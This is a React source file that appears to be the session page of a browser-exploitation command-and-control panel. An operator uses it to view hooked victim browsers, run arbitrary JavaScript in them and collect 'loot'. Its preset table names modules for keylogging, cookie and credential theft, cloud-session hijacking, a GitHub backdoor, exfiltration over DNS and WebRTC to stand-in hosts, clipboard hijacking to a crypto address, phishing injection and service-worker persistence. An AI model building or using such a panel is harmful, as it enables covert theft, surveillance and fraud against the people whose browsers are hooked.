import React, { useEffect, useState, useCallback } from 'react';
import { useParams, useNavigate } from 'react-router-dom';
import { getSession, killSession, getTasks, getModules, sendTask, stopTask, getSessionLoot } from '../api';
import { timeAgo } from '../utils';
import realtime from '../ws/realtime';
import Terminal from '../components/Terminal';

const MODULE_EXAMPLES = {
  'creds/autofill_grab':     { waitTime: 3000 },
  'creds/clipboard_monitor': { interval: 1000, duration: 30000 },
  'creds/cookie_steal':      {},
  'creds/form_grabber':      {},
  'creds/keylogger':         { duration: 30000 },

  'cloud/aws_session':       {},
  'cloud/azure_session':     {},
  'cloud/gcp_session':       {},
  'cloud/github_backdoor':   {},
  'cloud/o365_mail':         {},
  'cloud/slack_dump':        {},

  'exfil/beacon':            { url: '/collect/beacon', data: 'exfiltrated_data_here' },
  'exfil/css_leak':          { selector: 'input[type="password"]', callback_url: '/collect/css' },
  'exfil/dns_prefetch':      { data: 'secret', domain: 'exfil.example.com', delay: 50 },
  'exfil/steganography':     { data: 'hidden message', bits: 1 },
  'exfil/webrtc_channel':    { data: 'exfil_payload', stun_server: 'stun:stun.l.google.com:19302' },

  'manipulate/clipboard_hijack': { crypto_addresses: { btc: '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa' } },
  'manipulate/content_swap': {
    replacements: [
      { old_text: 'Welcome', new_text: 'Session expired' },
      { selector: '#main-content', content: '<h1>Maintenance</h1>' }
    ]
  },
  'manipulate/download_drop': { filename: 'update.html', url: '/hook.js' },
  'manipulate/phish_inject':  { template: 'microsoft', redirect_url: '' },

  'network/http_proxy':       { pollInterval: 3000 },
  'network/intranet_spider':  { depth: 2, maxPages: 50 },
  'network/websocket_scan':   { targets: ['localhost:8080', 'localhost:3000', 'localhost:9090'], timeout: 5000 },

  'persist/cache_poison':     {},
  'persist/push_subscribe':   {},
  'persist/sw_install':       {},

  'recon/app_enum':           { timeout: 2000 },
  'recon/dom_dump':           {},
  'recon/fingerprint':        {},
  'recon/network_map':        {},
  'recon/port_scan':          { target: '192.168.1.1', ports: [80, 443, 8080, 8443, 3389, 22] },
  'recon/resource_enum':      {},
  'recon/storage_dump':       {},

  'spread/link_poison':       { redirect_url: '/phish' },
  'spread/shared_worker':     {},

  'spy/dom_watcher':          { selector: 'body', attributes: true, childList: true },
  'spy/input_mirror':         {},
  'spy/request_intercept':    {},
  'spy/screencast':           { interval: 3000, quality: 0.6 },
  'spy/screenshot':           { format: 'png', quality: 0.8 },
  'spy/tab_monitor':          {},
};

const STATUS_COLORS = {
  active:   'bg-green-500',
  inactive: 'bg-yellow-500',
  dead:     'bg-red-500',
};

export default function SessionDetail() {
  const { id } = useParams();
  const navigate = useNavigate();
  const [session, setSession] = useState(null);
  const [tasks, setTasks] = useState([]);
  const [modules, setModules] = useState([]);
  const [loot, setLoot] = useState([]);
  const [loading, setLoading] = useState(true);
  const [error, setError] = useState(null);

  // Module runner state
  const [selectedModule, setSelectedModule] = useState('');
  const [moduleArgs, setModuleArgs] = useState('{}');
  const [sending, setSending] = useState(false);

  // Expanded task result
  const [expandedTask, setExpandedTask] = useState(null);

  // Kill confirmation
  const [confirmKill, setConfirmKill] = useState(false);

  const fetchData = useCallback(async () => {
    try {
      const [sessData, taskData, modData, lootData] = await Promise.all([
        getSession(id),
        getTasks(id),
        getModules(),
        getSessionLoot(id).catch(() => []),
      ]);
      setSession(sessData);
      setTasks(Array.isArray(taskData) ? taskData : []);
      setModules(modData?.modules ?? (Array.isArray(modData) ? modData : []));
      setLoot(lootData?.items ?? (Array.isArray(lootData) ? lootData : []));
      setError(null);
    } catch (err) {
      setError(err.message);
    } finally {
      setLoading(false);
    }
  }, [id]);

  useEffect(() => {
    fetchData();
    const interval = setInterval(fetchData, 15000);
    const unsub = realtime.subscribe('*', (msg) => {
      const type = msg.type || msg.event;
      if (type === 'task_complete' || type === 'session_update' || type === 'loot_new') {
        fetchData();
      }
    });
    return () => { clearInterval(interval); unsub(); };
  }, [fetchData]);

  async function handleRunModule() {
    if (!selectedModule) return;
    setSending(true);
    try {
      let args = {};
      try { args = JSON.parse(moduleArgs); } catch { args = {}; }
      await sendTask(id, selectedModule, args);
      setModuleArgs('{}');
      setTimeout(fetchData, 1000);
    } catch (err) {
      setError(`Failed to send task: ${err.message}`);
    } finally {
      setSending(false);
    }
  }

  async function handleKill() {
    try {
      await killSession(id);
      navigate('/sessions');
    } catch (err) {
      setError(`Failed to kill session: ${err.message}`);
    }
  }

  async function handleStopTask(taskId) {
    try {
      await stopTask(id, taskId);
      setTimeout(fetchData, 500);
    } catch (err) {
      setError(`Failed to stop task: ${err.message}`);
    }
  }

  async function handleEval(code) {
    try {
      const result = await sendTask(id, 'eval', { code });
      setTimeout(fetchData, 1500);
      return result;
    } catch (err) {
      throw err;
    }
  }

  if (loading) {
    return (
      <div className="flex items-center justify-center h-full">
        <span className="text-gray-500 text-sm">Loading session...</span>
      </div>
    );
  }

  if (!session) {
    return (
      <div className="p-6 text-center">
        <p className="text-gray-500">Session not found.</p>
        <button onClick={() => navigate('/sessions')} className="text-red-400 text-sm mt-2 hover:underline">
          Back to sessions
        </button>
      </div>
    );
  }

  return (
    <div className="p-6 space-y-6">
      {error && (
        <div className="bg-red-900/30 border border-red-800 text-red-300 text-sm px-4 py-2 rounded-md">
          {error}
        </div>
      )}

      {/* Session header */}
      <div className="bg-gray-900 border border-gray-800 rounded-lg p-5">
        <div className="flex items-start justify-between">
          <div className="space-y-3">
            <div className="flex items-center gap-3">
              <span className={`w-3 h-3 rounded-full ${STATUS_COLORS[session.status] || 'bg-gray-500'} ${session.status === 'active' ? 'status-active' : ''}`} />
              <h2 className="text-lg font-semibold text-gray-100">Session</h2>
              <span className="font-mono text-xs text-gray-500">{session.id}</span>
            </div>

            <div className="grid grid-cols-2 md:grid-cols-4 gap-4 text-sm">
              <InfoField label="IP" value={session.ip} mono />
              <InfoField label="Status" value={session.status} />
              <InfoField label="Vector" value={session.vector || '-'} />
              <InfoField label="First Seen" value={timeAgo(session.first_seen)} />
            </div>

            <div className="text-sm">
              <span className="text-gray-500 text-xs">User Agent</span>
              <p className="text-gray-300 font-mono text-xs mt-0.5 break-all">{session.user_agent}</p>
            </div>

            {session.fingerprint && (
              <div className="text-sm">
                <span className="text-gray-500 text-xs">Fingerprint</span>
                <pre className="code-block text-xs mt-1 max-h-32 overflow-y-auto">
                  {typeof session.fingerprint === 'string'
                    ? session.fingerprint
                    : JSON.stringify(session.fingerprint, null, 2)}
                </pre>
              </div>
            )}
          </div>

          {/* Kill button */}
          <div>
            {confirmKill ? (
              <div className="flex items-center gap-2">
                <button
                  onClick={handleKill}
                  className="px-3 py-1.5 bg-red-600 hover:bg-red-500 text-white text-xs font-medium rounded transition-colors"
                >
                  Confirm Kill
                </button>
                <button
                  onClick={() => setConfirmKill(false)}
                  className="px-3 py-1.5 bg-gray-700 hover:bg-gray-600 text-gray-300 text-xs rounded transition-colors"
                >
                  Cancel
                </button>
              </div>
            ) : (
              <button
                onClick={() => setConfirmKill(true)}
                className="px-3 py-1.5 bg-red-900/50 hover:bg-red-800 text-red-400 text-xs font-medium rounded border border-red-800 transition-colors"
              >
                Kill Session
              </button>
            )}
          </div>
        </div>
      </div>

      <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
        {/* Module runner */}
        <div className="bg-gray-900 border border-gray-800 rounded-lg p-4 space-y-3">
          <h3 className="text-sm font-medium text-gray-400 uppercase tracking-wide">
            Run Module
          </h3>

          <div className="space-y-2">
            <select
              value={selectedModule}
              onChange={(e) => {
                const mod = e.target.value;
                setSelectedModule(mod);
                const example = MODULE_EXAMPLES[mod];
                setModuleArgs(example ? JSON.stringify(example, null, 2) : '{}');
              }}
              className="w-full px-3 py-2 bg-neutral-900 border border-gray-700 rounded-md text-gray-200
                         text-sm focus:outline-none focus:border-red-500 transition-colors"
            >
              <option value="">Select a module...</option>
              {modules.map((mod) => (
                <option key={`${mod.category}/${mod.name}`} value={`${mod.category}/${mod.name}`}>
                  [{mod.category}] {mod.name}
                </option>
              ))}
            </select>

            <textarea
              value={moduleArgs}
              onChange={(e) => setModuleArgs(e.target.value)}
              placeholder='{"key": "value"}'
              rows={Math.min(Math.max(moduleArgs.split('\n').length, 2), 10)}
              className="w-full px-3 py-2 bg-neutral-900 border border-gray-700 rounded-md text-gray-200
                         font-mono text-xs placeholder-gray-600
                         focus:outline-none focus:border-red-500 transition-colors resize-y"
            />

            <button
              onClick={handleRunModule}
              disabled={!selectedModule || sending}
              className="px-4 py-2 bg-red-600 hover:bg-red-500 disabled:bg-gray-700 disabled:text-gray-500
                         text-white text-sm font-medium rounded-md transition-colors"
            >
              {sending ? 'Sending...' : 'Run'}
            </button>
          </div>
        </div>

        {/* JS Console */}
        <div className="bg-gray-900 border border-gray-800 rounded-lg p-4">
          <h3 className="text-sm font-medium text-gray-400 uppercase tracking-wide mb-3">
            JS Console
          </h3>
          <Terminal onSend={handleEval} />
        </div>
      </div>

      {/* Task History */}
      <div className="bg-gray-900 border border-gray-800 rounded-lg overflow-hidden">
        <div className="px-4 py-3 border-b border-gray-800">
          <h3 className="text-sm font-medium text-gray-400 uppercase tracking-wide">
            Task History ({tasks.length})
          </h3>
        </div>

        {tasks.length === 0 ? (
          <div className="p-8 text-center text-gray-600 text-sm">No tasks yet.</div>
        ) : (
          <table className="w-full text-sm">
            <thead>
              <tr className="border-b border-gray-800 text-gray-500 text-xs uppercase tracking-wider">
                <th className="text-left px-4 py-2">Module</th>
                <th className="text-left px-4 py-2">Status</th>
                <th className="text-left px-4 py-2">Result</th>
                <th className="text-left px-4 py-2">Created</th>
                <th className="text-left px-4 py-2">Completed</th>
                <th className="text-left px-4 py-2 w-16"></th>
              </tr>
            </thead>
            <tbody className="divide-y divide-gray-800">
              {tasks.map((task) => (
                <React.Fragment key={task.id}>
                  <tr
                    onClick={() => setExpandedTask(expandedTask === task.id ? null : task.id)}
                    className="hover:bg-gray-800/50 cursor-pointer transition-colors"
                  >
                    <td className="px-4 py-2 font-mono text-cyan-400 text-xs">{task.module_name}</td>
                    <td className="px-4 py-2">
                      <TaskStatusBadge status={task.status} />
                    </td>
                    <td className="px-4 py-2 text-gray-400 text-xs font-mono truncate max-w-xs">
                      {task.result
                        ? (typeof task.result === 'string' ? task.result : JSON.stringify(task.result)).slice(0, 60)
                        : '-'}
                    </td>
                    <td className="px-4 py-2 text-xs text-gray-500">{timeAgo(task.created_at)}</td>
                    <td className="px-4 py-2 text-xs text-gray-500">{timeAgo(task.completed_at)}</td>
                    <td className="px-4 py-2">
                      {['pending', 'sent', 'running'].includes(task.status) && (
                        <button
                          onClick={(e) => { e.stopPropagation(); handleStopTask(task.id); }}
                          className="px-2 py-1 bg-red-900/40 hover:bg-red-800 text-red-400 text-xs rounded border border-red-800/50 transition-colors"
                        >
                          Stop
                        </button>
                      )}
                    </td>
                  </tr>
                  {expandedTask === task.id && task.result && (
                    <tr>
                      <td colSpan={6} className="px-4 py-3 bg-neutral-900">
                        <pre className="code-block text-xs overflow-x-auto max-h-64 overflow-y-auto">
                          {typeof task.result === 'string'
                            ? task.result
                            : JSON.stringify(task.result, null, 2)}
                        </pre>
                      </td>
                    </tr>
                  )}
                </React.Fragment>
              ))}
            </tbody>
          </table>
        )}
      </div>

      {/* Session Loot */}
      {loot.length > 0 && (
        <div className="bg-gray-900 border border-gray-800 rounded-lg overflow-hidden">
          <div className="px-4 py-3 border-b border-gray-800">
            <h3 className="text-sm font-medium text-gray-400 uppercase tracking-wide">
              Loot ({loot.length})
            </h3>
          </div>
          <div className="divide-y divide-gray-800">
            {loot.map((item, i) => (
              <div key={item.id || i} className="px-4 py-3">
                <div className="flex items-center gap-2 mb-1">
                  <span className="badge bg-yellow-900/50 text-yellow-400">
                    {item.category || 'misc'}
                  </span>
                  {item.source && (
                    <span className="text-xs text-gray-500 font-mono">{item.source}</span>
                  )}
                </div>
                <pre className="code-block text-xs max-h-32 overflow-y-auto">
                  {typeof item.data === 'string' ? item.data : JSON.stringify(item.data, null, 2)}
                </pre>
              </div>
            ))}
          </div>
        </div>
      )}
    </div>
  );
}

function InfoField({ label, value, mono }) {
  return (
    <div>
      <span className="text-gray-500 text-xs">{label}</span>
      <p className={`text-gray-300 text-sm mt-0.5 ${mono ? 'font-mono' : ''}`}>{value}</p>
    </div>
  );
}

function TaskStatusBadge({ status }) {
  const colors = {
    pending:   'bg-gray-800 text-gray-400',
    sent:      'bg-yellow-900/50 text-yellow-400',
    running:   'bg-blue-900/50 text-blue-400',
    completed: 'bg-green-900/50 text-green-400',
    failed:    'bg-red-900/50 text-red-400',
    cancelled: 'bg-orange-900/50 text-orange-400',
  };
  return (
    <span className={`badge ${colors[status] || 'bg-gray-800 text-gray-400'}`}>
      {status}
    </span>
  );
}
